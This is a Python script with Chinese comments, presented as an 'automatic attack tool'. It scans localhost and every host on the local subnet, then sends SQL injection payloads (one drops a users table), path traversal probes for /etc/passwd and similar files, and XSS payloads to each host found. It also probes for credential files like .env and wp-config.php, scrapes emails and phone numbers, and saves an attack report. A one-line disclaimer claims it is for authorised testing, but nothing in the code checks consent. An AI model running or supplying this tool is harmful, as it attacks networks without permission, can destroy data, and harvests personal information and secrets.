#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
簡化自動攻擊工具
能夠自動發現和攻擊網站，無需手動輸入URL
⚠️ 僅供授權安全測試使用 ⚠️
"""

import requests
import json
import os
import sys
import time
import random
import re
import socket
import subprocess
from datetime import datetime

class SimpleAutoAttacker:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.discovered_targets = []
        self.attack_results = {}
        
    def discover_local_targets(self):
        """發現本地目標"""
        print("[+] 發現本地目標...")
        
        targets = []
        
        # 常見的本地服務
        local_services = [
            'http://localhost',
            'http://127.0.0.1',
            'http://localhost:8080',
            'http://localhost:3000',
            'http://localhost:5000',
            'http://localhost:8000',
            'http://localhost:9000',
            'https://localhost',
            'http://admin.localhost',
            'http://api.localhost'
        ]
        
        for url in local_services:
            try:
                response = self.session.get(url, timeout=3)
                if response.status_code == 200:
                    targets.append(url)
                    print(f"[!] 發現本地服務: {url}")
            except:
                continue
                
        # 掃描本地網絡
        try:
            # 獲取本機IP
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            local_ip = s.getsockname()[0]
            s.close()
            
            print(f"[+] 本機IP: {local_ip}")
            
            # 掃描同網段
            network_base = '.'.join(local_ip.split('.')[:-1])
            
            for i in range(1, 255):
                target_ip = f"{network_base}.{i}"
                
                # 測試常見端口
                for port in [80, 443, 8080, 8443, 3000, 5000, 8000]:
                    try:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(1)
                        result = sock.connect_ex((target_ip, port))
                        sock.close()
                        
                        if result == 0:
                            protocol = 'https' if port in [443, 8443] else 'http'
                            url = f"{protocol}://{target_ip}"
                            if port not in [80, 443]:
                                url += f":{port}"
                            
                            if url not in targets:
                                targets.append(url)
                                print(f"[!] 發現網絡目標: {url}")
                            break
                            
                    except:
                        continue
                        
        except Exception as e:
            print(f"[-] 網絡掃描失敗: {e}")
            
        self.discovered_targets = targets
        print(f"\n[+] 總共發現 {len(targets)} 個目標")
        return targets
        
    def attack_target(self, url):
        """攻擊單個目標"""
        print(f"\n[+] 攻擊目標: {url}")
        
        result = {
            'target': url,
            'attack_time': datetime.now().isoformat(),
            'vulnerabilities': [],
            'extracted_data': {},
            'success': False
        }
        
        try:
            # 測試連接
            response = self.session.get(url, timeout=10)
            result['success'] = True
            result['status_code'] = response.status_code
            result['server'] = response.headers.get('Server', 'Unknown')
            
            # 提取基本信息
            result['extracted_data']['title'] = self.extract_title(response.text)
            result['extracted_data']['emails'] = self.extract_emails(response.text)
            result['extracted_data']['phones'] = self.extract_phones(response.text)
            
            # 掃描漏洞
            vulnerabilities = self.scan_vulnerabilities(url)
            result['vulnerabilities'] = vulnerabilities
            
            # 嘗試提取敏感文件
            sensitive_files = self.extract_sensitive_files(url)
            result['extracted_data']['sensitive_files'] = sensitive_files
            
            print(f"[!] 攻擊成功: {url}")
            print(f"    - 狀態碼: {response.status_code}")
            print(f"    - 服務器: {result['server']}")
            print(f"    - 標題: {result['extracted_data']['title']}")
            print(f"    - 漏洞數量: {len(vulnerabilities)}")
            
        except Exception as e:
            print(f"[-] 攻擊失敗: {url} - {e}")
            
        return result
        
    def extract_title(self, html_content):
        """提取頁面標題"""
        title_match = re.search(r'<title>(.*?)</title>', html_content, re.IGNORECASE)
        return title_match.group(1) if title_match else "No title"
        
    def extract_emails(self, content):
        """提取電子郵件"""
        emails = re.findall(r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b', content)
        return list(set(emails))
        
    def extract_phones(self, content):
        """提取電話號碼"""
        phones = re.findall(r'\b\d{3}[-.]?\d{3}[-.]?\d{4}\b', content)
        return list(set(phones))
        
    def scan_vulnerabilities(self, url):
        """掃描漏洞"""
        vulnerabilities = []
        
        # SQL注入測試
        sql_payloads = [
            "' OR '1'='1",
            "'; DROP TABLE users--",
            "admin'--",
            "1' AND 1=1--"
        ]
        
        for payload in sql_payloads:
            try:
                test_url = f"{url}?id={payload}"
                response = self.session.get(test_url, timeout=5)
                
                if any(error in response.text.lower() for error in ['sql', 'mysql', 'error', 'syntax']):
                    vulnerabilities.append({
                        'type': 'SQL Injection',
                        'payload': payload,
                        'url': test_url
                    })
                    print(f"[!] 發現SQL注入: {test_url}")
                    
            except:
                continue
                
        # 目錄遍歷測試
        traversal_paths = [
            '../', '..\\', '/etc/passwd',
            'c:\\windows\\system32\\drivers\\etc\\hosts'
        ]
        
        for path in traversal_paths:
            try:
                test_url = f"{url}{path}"
                response = self.session.get(test_url, timeout=5)
                
                if response.status_code == 200 and len(response.text) > 0:
                    vulnerabilities.append({
                        'type': 'Directory Traversal',
                        'path': path,
                        'url': test_url
                    })
                    print(f"[!] 發現目錄遍歷: {test_url}")
                    
            except:
                continue
                
        # XSS測試
        xss_payloads = [
            '<script>alert("XSS")</script>',
            '<img src=x onerror=alert("XSS")>',
            'javascript:alert("XSS")'
        ]
        
        for payload in xss_payloads:
            try:
                test_url = f"{url}?q={payload}"
                response = self.session.get(test_url, timeout=5)
                
                if payload in response.text:
                    vulnerabilities.append({
                        'type': 'XSS',
                        'payload': payload,
                        'url': test_url
                    })
                    print(f"[!] 發現XSS: {test_url}")
                    
            except:
                continue
                
        return vulnerabilities
        
    def extract_sensitive_files(self, url):
        """提取敏感文件"""
        sensitive_files = []
        
        # 常見的敏感文件路徑
        file_paths = [
            '/config.php', '/config.ini', '/database.php',
            '/wp-config.php', '/.env', '/backup.sql',
            '/admin', '/admin.php', '/login.php',
            '/.git/config', '/.svn/entries',
            '/phpinfo.php', '/info.php'
        ]
        
        for path in file_paths:
            try:
                file_url = url + path
                response = self.session.get(file_url, timeout=5)
                
                if response.status_code == 200:
                    sensitive_files.append({
                        'path': path,
                        'url': file_url,
                        'size': len(response.text),
                        'content_type': response.headers.get('content-type', 'unknown')
                    })
                    print(f"[!] 發現敏感文件: {file_url}")
                    
            except:
                continue
                
        return sensitive_files
        
    def auto_attack_all(self):
        """自動攻擊所有目標"""
        print("🔥 簡化自動攻擊工具 🔥")
        print("=" * 50)
        
        # 發現目標
        targets = self.discover_local_targets()
        
        if not targets:
            print("[-] 沒有發現任何目標")
            return
            
        print(f"\n[+] 開始自動攻擊 {len(targets)} 個目標...")
        
        for i, target in enumerate(targets, 1):
            print(f"\n[{i}/{len(targets)}] 攻擊目標: {target}")
            result = self.attack_target(target)
            self.attack_results[target] = result
            
            # 避免過於頻繁的請求
            time.sleep(random.uniform(1, 2))
            
        # 生成攻擊報告
        self.generate_attack_report()
        
    def generate_attack_report(self):
        """生成攻擊報告"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        report_file = f"simple_attack_report_{timestamp}.json"
        
        successful_attacks = sum(1 for result in self.attack_results.values() if result['success'])
        total_vulnerabilities = sum(len(result['vulnerabilities']) for result in self.attack_results.values())
        total_emails = sum(len(result['extracted_data'].get('emails', [])) for result in self.attack_results.values())
        total_phones = sum(len(result['extracted_data'].get('phones', [])) for result in self.attack_results.values())
        total_sensitive_files = sum(len(result['extracted_data'].get('sensitive_files', [])) for result in self.attack_results.values())
        
        report = {
            'attack_timestamp': datetime.now().isoformat(),
            'total_targets': len(self.discovered_targets),
            'successful_attacks': successful_attacks,
            'total_vulnerabilities': total_vulnerabilities,
            'total_emails_extracted': total_emails,
            'total_phones_extracted': total_phones,
            'total_sensitive_files': total_sensitive_files,
            'attack_results': self.attack_results,
            'summary': {
                'success_rate': f"{successful_attacks}/{len(self.attack_results)}" if self.attack_results else "0/0",
                'vulnerability_rate': f"{total_vulnerabilities}/{len(self.attack_results)}" if self.attack_results else "0/0"
            }
        }
        
        with open(report_file, 'w', encoding='utf-8') as f:
            json.dump(report, f, indent=2, ensure_ascii=False)
            
        print(f"\n[+] 攻擊報告已保存: {report_file}")
        print(f"[+] 發現目標數量: {len(self.discovered_targets)}")
        print(f"[+] 成功攻擊數量: {successful_attacks}")
        print(f"[+] 發現漏洞數量: {total_vulnerabilities}")
        print(f"[+] 提取電子郵件: {total_emails}")
        print(f"[+] 提取電話號碼: {total_phones}")
        print(f"[+] 發現敏感文件: {total_sensitive_files}")
        
        # 顯示攻擊摘要
        print("\n[+] 攻擊摘要:")
        for target, result in self.attack_results.items():
            if result['success']:
                vuln_count = len(result['vulnerabilities'])
                email_count = len(result['extracted_data'].get('emails', []))
                file_count = len(result['extracted_data'].get('sensitive_files', []))
                print(f"  - {target}: {vuln_count} 漏洞, {email_count} 郵箱, {file_count} 敏感文件")

def main():
    attacker = SimpleAutoAttacker()
    
    try:
        attacker.auto_attack_all()
        print("\n[+] 自動攻擊完成！")
        
    except KeyboardInterrupt:
        print("\n[-] 攻擊被中斷")
    except Exception as e:
        print(f"\n[-] 攻擊失敗: {e}")

if __name__ == "__main__":
    main() 